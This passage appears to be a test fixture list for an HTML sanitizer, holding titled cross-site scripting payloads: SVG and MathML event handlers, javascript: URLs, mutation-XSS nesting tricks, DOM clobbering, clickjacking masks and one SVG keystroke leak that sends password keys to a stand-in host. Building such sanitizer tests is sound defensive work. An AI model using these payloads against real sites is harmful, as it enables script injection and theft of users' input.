      '<div id="89"><svg xmlns="http://www.w3.org/2000/svg">\n<set attributeName="onmouseover" to="alert(89)"/>\n<animate attributeName="onunload" to="alert(89)"/>\n</svg>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 146',
    payload:
      '<div id="90"><!-- Up to Opera 10.63 -->\n<div style=content:url(test2.svg)></div>\n\n<!-- Up to Opera 11.64 - see link below -->\n\n<!-- Up to Opera 12.x -->\n<div style="background:url(test5.svg)">PRESS ENTER</div>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 147',
    payload:
      '<div id="91">[A]\n<? foo="><script>alert(91)</script>">\n<! foo="><script>alert(91)</script>">\n</ foo="><script>alert(91)</script>">\n[B]\n<? foo="><x foo=\'?><script>alert(91)</script>\'>">\n[C]\n<! foo="[[[x]]"><x foo="]foo><script>alert(91)</script>">\n[D]\n<% foo><x foo="%><script>alert(91)</script>">//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 148',
    payload:
      '<div id="92"><div style="background:url(http://foo.f/f oo/;color:red/*/foo.jpg);">X</div>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 149',
    payload:
      '<div id="93"><div style="list-style:url(http://foo.f)\u0010url(javascript:alert(93));">X</div>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 150',
    payload:
      '<div id="94"><svg xmlns="http://www.w3.org/2000/svg">\n<handler xmlns:ev="http://www.w3.org/2001/xml-events" ev:event="load">alert(94)</handler>\n</svg>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 151',
    payload:
      '<div id="95"><svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">\n<feImage>\n<set attributeName="xlink:href" to="data:image/svg+xml;charset=utf-8;base64,\nPHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciPjxzY3JpcHQ%2BYWxlcnQoMSk8L3NjcmlwdD48L3N2Zz4NCg%3D%3D"/>\n</feImage>\n</svg>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 152',
    payload:
      '<div id="96"><iframe src=mhtml:http://html5sec.org/test.html!xss.html></iframe>\n<iframe src=mhtml:http://html5sec.org/test.gif!xss.html></iframe>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 153',
    payload:
      "<div id=\"97\"><!-- IE 5-9 -->\n<div id=d><x xmlns=\"><iframe onload=alert(97)\"></div>\n<script>d.innerHTML+='';</script>\n<!-- IE 10 in IE5-9 Standards mode -->\n<div id=d><x xmlns='\"><iframe onload=alert(2)//'></div>\n<script>d.innerHTML+='';</script>//[\"'`-->]]>]</div>",
  },
  {
    title: 'Payload 154',
    payload:
      '<div id="98"><div id=d><div style="font-family:\'sans\u0017\u0002F\u0002A\u0012\u0002A\u0002F\u0003B color\u0003Ared\u0003B\'">X</div></div>\n<script>with(document.getElementById("d"))innerHTML=innerHTML</script>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 155',
    payload:
      '<div id="99">XXX<style>\n\n*{color:gre/**/en !/**/important} /* IE 6-9 Standards mode */\n\n<!--\n--><!--*{color:red}   /* all UA */\n\n*{background:url(xx //**/\red/*)} /* IE 6-7 Standards mode */\n\n</style>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 156',
    payload: '<div id="102"><img src="x` `<script>alert(102)</script>"` `>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 157',
    payload:
      '<div id="103"><script>history.pushState(0,0,\'/i/am/somewhere_else\');</script>//["\'`-->]]>]</div><div id="104"><svg xmlns="http://www.w3.org/2000/svg" id="foo">\n<x xmlns="http://www.w3.org/2001/xml-events" event="load" observer="foo" handler="data:image/svg+xml,%3Csvg%20xmlns%3D%22http%3A%2F%2Fwww.w3.org%2F2000%2Fsvg%22%3E%0A%3Chandler%20xml%3Aid%3D%22bar%22%20type%3D%22application%2Fecmascript%22%3E alert(104) %3C%2Fhandler%3E%0A%3C%2Fsvg%3E%0A#bar"/>\n</svg>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 158',
    payload:
      '<div id="105"><iframe src="data:image/svg-xml,%1F%8B%08%00%00%00%00%00%02%03%B3)N.%CA%2C(Q%A8%C8%CD%C9%2B%B6U%CA())%B0%D2%D7%2F%2F%2F%D7%2B7%D6%CB%2FJ%D77%B4%B4%B4%D4%AF%C8(%C9%CDQ%B2K%CCI-*%D10%D4%B4%D1%87%E8%B2%03"></iframe>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 159',
    payload: '<div id="106"><img src onerror /" \'"= alt=alert(106)//">//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 160',
    payload: '<div id="107"><title onpropertychange=alert(107)></title><title title=></title>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 161',
    payload:
      '<div id="108"><!-- IE 5-8 standards mode -->\n<a href=http://foo.bar/#x=`y></a><img alt="`><img src=xx onerror=alert(108)></a>">\n<!-- IE 5-9 standards mode -->\n<!a foo=x=`y><img alt="`><img src=xx onerror=alert(2)//">\n<?a foo=x=`y><img alt="`><img src=xx onerror=alert(3)//">//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 162',
    payload:
      '<div id="109"><svg xmlns="http://www.w3.org/2000/svg">\n<a id="x"><rect fill="white" width="1000" height="1000"/></a>\n<rect  fill="white" style="clip-path:url(test3.svg#a);fill:url(#b);filter:url(#c);marker:url(#d);mask:url(#e);stroke:url(#f);"/>\n</svg>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 163',
    payload:
      '<div id="110"><svg xmlns="http://www.w3.org/2000/svg">\n<path d="M0,0" style="marker-start:url(test4.svg#a)"/>\n</svg>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 164',
    payload: '<div id="111"><div style="background:url(/f#[a]oo/;color:red/*/foo.jpg);">X</div>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 165',
    payload:
      '<div id="112"><div style="font-family:foo{bar;background:url(http://foo.f/oo};color:red/*/foo.jpg);">X</div>//["\'`-->]]>]</div><div id="113"><div id="x">XXX</div>\n<style>\n\n#x{font-family:foo[bar;color:green;}\n\n#y];color:red;{}\n\n</style>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 166',
    payload:
      '<div id="114"><x style="background:url(\'x[a];color:red;/*\')">XXX</x>//["\'`-->]]>]</div><div id="115"><!--[if]><script>alert(115)</script -->\n<!--[if<img src=x onerror=alert(2)//]> -->//["\'`-->]]>]</div>',
  },
  {
    title: 'XML',
    payload:
      '<div id="116"><div id="x">x</div>\n<xml:namespace prefix="t">\n<import namespace="t" implementation="#default#time2">\n<t:set attributeName="innerHTML" targetElement="x" to="<img\u000bsrc=x\u000bonerror\u000b=alert(116)>">//["\'`-->]]>]</div>',
  },
  {
    title: 'iframe',
    payload:
      '<div id="117"><a href="http://attacker.org">\n    <iframe src="http://example.org/"></iframe>\n</a>//["\'`-->]]>]</div>',
  },
  {
    title: 'Drag & drop',
    payload:
      '<div id="118"><div draggable="true" ondragstart="event.dataTransfer.setData(\'text/plain\',\'malicious code\');">\n    <h1>Drop me</h1>\n</div>\n<iframe src="http://www.example.org/dropHere.html"></iframe>//["\'`-->]]>]</div>',
  },
  {
    title: 'view-source',
    payload:
      '<div id="119"><iframe src="view-source:http://www.example.org/" frameborder="0" style="width:400px;height:180px"></iframe>',
  },
  {
    title: 'Payload 171',
    payload: '<textarea type="text" cols="50" rows="10"></textarea>//["\'`-->]]>]</div>',
  },
  {
    title: 'window.open',
    payload:
      '<div id="120"><script>\nfunction makePopups(){\n    for (i=1;i<6;i++) {\n        window.open(\'popup.html\',\'spam\'+i,\'width=50,height=50\');\n    }\n}\n</script>\n<body>\n<a href="#" onclick="makePopups()">Spam</a>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 173',
    payload:
      '<div id="121"><html xmlns="http://www.w3.org/1999/xhtml"\nxmlns:svg="http://www.w3.org/2000/svg">\n<body style="background:gray">\n<iframe src="http://example.com/" style="width:800px; height:350px; border:none; mask: url(#maskForClickjacking);"/>\n<svg:svg>\n<svg:mask id="maskForClickjacking" maskUnits="objectBoundingBox" maskContentUnits="objectBoundingBox">\n    <svg:rect x="0.0" y="0.0" width="0.373" height="0.3" fill="white"/>\n    <svg:circle cx="0.45" cy="0.7" r="0.075" fill="white"/>\n</svg:mask>\n</svg:svg>\n</body>\n</html>//["\'`-->]]>]</div>',
  },
  {
    title: 'iframe (sandboxed)',
    payload:
      '<div id="122"><iframe sandbox="allow-same-origin allow-forms allow-scripts" src="http://example.org/"></iframe>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 175',
    payload:
      '<div id="123"><span class=foo>Some text</span>\n<a class=bar href="http://www.example.org">www.example.org</a>\n<script src="http://code.jquery.com/jquery-1.4.4.js"></script>\n<script>\n$("span.foo").click(function() {\nalert(\'foo\');\n$("a.bar").click();\n});\n$("a.bar").click(function() {\nalert(\'bar\');\nlocation="http://html5sec.org";\n});\n</script>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 176',
    payload:
      '<div id="124"><script src="/example.com\foo.js"></script> // Safari 5.0, Chrome 9, 10\n<script src="\\example.com\foo.js"></script> // Safari 5.0//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 177',
    payload:
      '<div id="125"><?xml version="1.0"?><?xml-stylesheet type="text/xml" href="#stylesheet"?><!DOCTYPE doc [<!ATTLIST xsl:stylesheet  id    ID    #REQUIRED>]><svg xmlns="http://www.w3.org/2000/svg">    <xsl:stylesheet id="stylesheet" version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">        <xsl:template match="/">            <iframe xmlns="http://www.w3.org/1999/xhtml" src="javascript:alert(125)"></iframe>        </xsl:template>    </xsl:stylesheet>    <circle fill="red" r="40"></circle></svg>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 178',
    payload:
      '<div id="126"><object id="x" classid="clsid:CB927D12-4FF7-4a9e-A169-56E4B8A75598"></object>\n<object classid="clsid:02BF25D5-8C17-4B23-BC80-D3488ABDDC6B" onqt_error="alert(126)" style="behavior:url(#x);"><param name=postdomevents /></object>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 179',
    payload:
      '<div id="127"><svg xmlns="http://www.w3.org/2000/svg" id="x">\n<listener event="load" handler="#y" xmlns="http://www.w3.org/2001/xml-events" observer="x"/>\n<handler id="y">alert(127)</handler>\n</svg>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 180',
    payload: '<div id="128"><svg><style><img/src=x onerror=alert(128)// </b>//["\'`-->]]>]</div>',
  },
  {
    title: 'Inline SVG (data-uri)',
    payload:
      '<div id="129"><svg><image style=\'filter:url("data:image/svg+xml,<svg xmlns=%22http://www.w3.org/2000/svg%22><script>parent.alert(129)</script></svg>")\'>\n<!--\nSame effect with\n<image filter=\'...\'>\n-->\n</svg>//["\'`-->]]>]</div>',
  },
  {
    title: 'MathML',
    payload:
      '<div id="130"><math href="javascript:alert(130)">CLICKME</math>\n<math>\n<!-- up to FF 13 -->\n<maction actiontype="statusline#http://google.com" xlink:href="javascript:alert(2)">CLICKME</maction>\n\n<!-- FF 14+ -->\n<maction actiontype="statusline" xlink:href="javascript:alert(3)">CLICKME<mtext>http://http://google.com</mtext></maction>\n</math>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 183',
    payload:
      '<div id="132"><!doctype html>\n<form>\n<label>type a,b,c,d - watch the network tab/traffic (JS is off, latest NoScript)</label>\n<br>\n<input name="secret" type="password">\n</form>\n<!-- injection --><svg height="50px">\n<image xmlns:xlink="http://www.w3.org/1999/xlink">\n<set attributeName="xlink:href" begin="accessKey(a)" to="//example.com/?a" />\n<set attributeName="xlink:href" begin="accessKey(b)" to="//example.com/?b" />\n<set attributeName="xlink:href" begin="accessKey(c)" to="//example.com/?c" />\n<set attributeName="xlink:href" begin="accessKey(d)" to="//example.com/?d" />\n</image>\n</svg>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 184',
    payload: '<div id="133"><!-- `<img/src=xxx onerror=alert(133)//--!>//["\'`-->]]>]</div>',
  },
  {
    title: 'XMP',
    payload:
      "<div id=\"134\"><xmp>\n<%\n</xmp>\n<img alt='%></xmp><img src=xx onerror=alert(134)//'>\n\n<script>\nx='<%'\n</script> %>/\nalert(2)\n</script>\n\nXXX\n<style>\n*['<!--']{}\n</style>\n-->{}\n*{color:red}</style>//[\"'`-->]]>]</div>",
  },
  {
    title: 'SVG',
    payload:
      '<div id="135"><?xml-stylesheet type="text/xsl" href="#" ?>\n<stylesheet xmlns="http://www.w3.org/TR/WD-xsl">\n<template match="/">\n<eval>new ActiveXObject(\'htmlfile\').parentWindow.alert(135)</eval>\n<if expr="new ActiveXObject(\'htmlfile\').parentWindow.alert(2)"></if>\n</template>\n</stylesheet>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 187',
    payload:
      '<div id="136"><form action="x" method="post">\n<input name="username" value="admin" />\n<input name="password" type="password" value="secret" />\n<input name="injected" value="injected" dirname="password" />\n<input type="submit">\n</form>//["\'`-->]]>]</div>',
  },
  {
    title: 'SVG',
    payload:
      '<div id="137"><svg>\n<a xmlns:xlink="http://www.w3.org/1999/xlink" xlink:href="?">\n<circle r="400"></circle>\n<animate attributeName="xlink:href" begin="0" from="javascript:alert(137)" to="&" />\n</a>//["\'`-->]]>]</div>',
  },
  {
    title: 'DOM clobbering: submit',
    payload: '<input name=submit>123',
  },
  {
    title: 'DOM clobbering: acceptCharset',
    payload: '<input name=acceptCharset>123',
  },
  {
    title: 'DOM clobbering: hasChildNodes',
    payload: '<form><input name=hasChildNodes>',
  },
  {
    title: 'Testing support for sizes and srcset',
    payload: '<img src="small.jpg" srcset="medium.jpg 1000w, large.jpg 2000w">',
  },
  {
    title: 'Testing support for inert',
    payload: '<div inert></div>',
  },
  {
    title: 'Tests against mXSS behavior with SVG in Chrome 77 and alike 1/2',
    payload: '<svg></p><textarea><title><style></textarea><img src=x onerror=alert(1)></style></title></svg>',
  },
  {
    title: 'Tests against mXSS behavior with SVG in Chrome 77 and alike 2/2',
    payload: '<svg></p><title><a id="</title><img src=x onerror=alert()>"></textarea></svg>',
  },
  {
    title: 'Tests against mXSS behavior with MathML in Chrome 77 and alike',
    payload: '<math></p><textarea><mi><style></textarea><img src=x onerror=alert(1)></mi></math>',
  },
  {
    title: 'Tests against mXSS behavior with SVG Templates in Chrome 77 and alike',
    payload: '<svg></p><title><template><style></title><img src=x onerror=alert(1)>',
  },
  {
    title: 'Tests against mXSS behavior with MathML Templates in Chrome 77 and alike',
    payload: '<math></br><textarea><mtext><template><style></textarea><img src=x onerror=alert(1)>',
  },
  {
    title: 'Fixed an exception coming from missing clobbering protection',
    payload: '<form><input name=namespaceURI>',
  },
  {
    title: 'Tests against mXSS behavior with embedded MathML/SVG',
    payload: '<svg></p><math><title><style><img src=x onerror=alert(1)></style></title>',
  },
  {
    title: 'Tests against attribute-based mXSS behavior 1/3',
    payload: '<svg><p><style><g title="</style><img src=x onerror=alert(1)>">',
  },
  {
    title: 'Tests against attribute-based mXSS behavior 2/3',
    payload: '<svg><foreignobject><p><style><p title="</style><iframe onload&#x3d;alert(1)<!--"></style>',
  },
  {
    title: 'Tests against attribute-based mXSS behavior 3/3',
    payload:
      '<math><annotation-xml encoding="text/html"><p><style><p title="</style><iframe onload&#x3d;alert(1)<!--"></style>',
  },
  {
    title: 'Tests against removal-based mXSS behavior 1/2',
    payload: "<xmp><svg><b><style><b title='</style><img>'>",
  },
  {
    title: 'Tests against removal-based mXSS behavior 2/2',
    payload: "<noembed><svg><b><style><b title='</style><img>'>",
  },
  {
    title: 'Tests against nesting-based mXSS behavior 1/5',
    payload: '<form><math><mtext></form><form><mglyph><style><img src=x onerror=alert(1)>',
  },
  {
    title: 'Tests against nesting-based mXSS behavior 2/5',
    payload: '<math><mtext><table><mglyph><style><math href=javascript:alert(1)>CLICKME</math>',
  },
  {
    title: 'Tests against nesting-based mXSS behavior 3/5',
    payload: '<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=alert(1)&gt;">',
  },
  {
    title: 'Tests against nesting-based mXSS behavior 4/5',
    payload:
      '<form><math><mtext></form><form><mglyph><svg><mtext><style><path id="</style><img onerror=alert(1) src>">',
  },
  {
    title: 'Tests against nesting-based mXSS behavior 5/5',
    payload: '<math><mtext><table><mglyph><svg><mtext><style><path id="</style><img onerror=alert(1) src>">',
  },
  {
    title: 'Tests against additional problems regarding HTML inside MathML 1/2',
    payload:
      '<math><mtext><h1><a><h6></a></h6><mglyph><svg><mtext><style><a title="</style><img src onerror=\'alert(1)\'>"></style></h1>',
  },
  {
    title: 'Tests against additional problems regarding HTML inside MathML 2/2',
    payload: '<!-- more soon -->',
  },
  {
    title: 'Test against fake-element-based namepsace-confusion abusing mXSS attacks 1/2',
    payload:
      'a<svg><xss><desc><noscript>&lt;/noscript>&lt;/desc>&lt;s>&lt/s>&lt;style>&lt;a title="&lt;/style>&lt;img src onerror=alert(1)>">',
  },
  {
    title: 'Test against fake-element-based namepsace-confusion abusing mXSS attacks 2/2',
    payload:
      "<math><mtext><option><FAKEFAKE><option></option><mglyph><svg><mtext><style><a title=\"</style><img src='#' onerror='alert(1)'>\">",
  },
  {
    title: 'Tests against proper handling of leading whitespaces',
    payload: ' ',
  },
  {
    title: 'Tests against proper handling of empty MathML containers',
    payload: '<div><math></math></div>',
  },
  {
    title: 'Tests against proper handling of is attributes (which cannot be removed)',
    payload: '<b is="foo">bar</b>',
  },
  {
    title: 'Tests against removal of templates inside select elements',
    payload: '<select><template><img src=x onerror=alert(1)></template></select>',
  },
  {
    title: 'Testing support for search',
    payload:
      '<header><h1>Movie website</h1><search><form action="./search/"><label for="movie">Find a Movie</label><input type="search" id="movie" name="q" /><button type="submit">Search</button></form></search></header>',
  },
  {
    title: "Does not remove the SVG 'mask-type' attribute",
    payload:
      '<svg viewBox="0 0 100 100" xmlns="http://www.w3.org/2000/svg"><mask id="a" mask-type="alpha"><rect width="100%" height="100%" fill="rgb(10% 10% 10% / 0.4)"></rect><circle cx="50" cy="50" r="35" fill="rgb(90% 90% 90% / 0.6)"></circle></mask><rect width="45" height="45" fill="red" mask="url(#a)"></rect></svg>',
  },
  {
    title: 'Testing support for command and commandfor',
    payload: '<button command="show-modal" commandfor="dialog">Show Modal</button>',
  },
  {
    title: 'Testing support for popovertarget and popovertargetaction',
    payload: '<button popovertargetaction="show" popovertarget="popover">Show Popover</button>',
  },
  {
    title: 'Testing support for selectedcontent',
    payload: '<selectedcontent></selectedcontent>',
  },
]
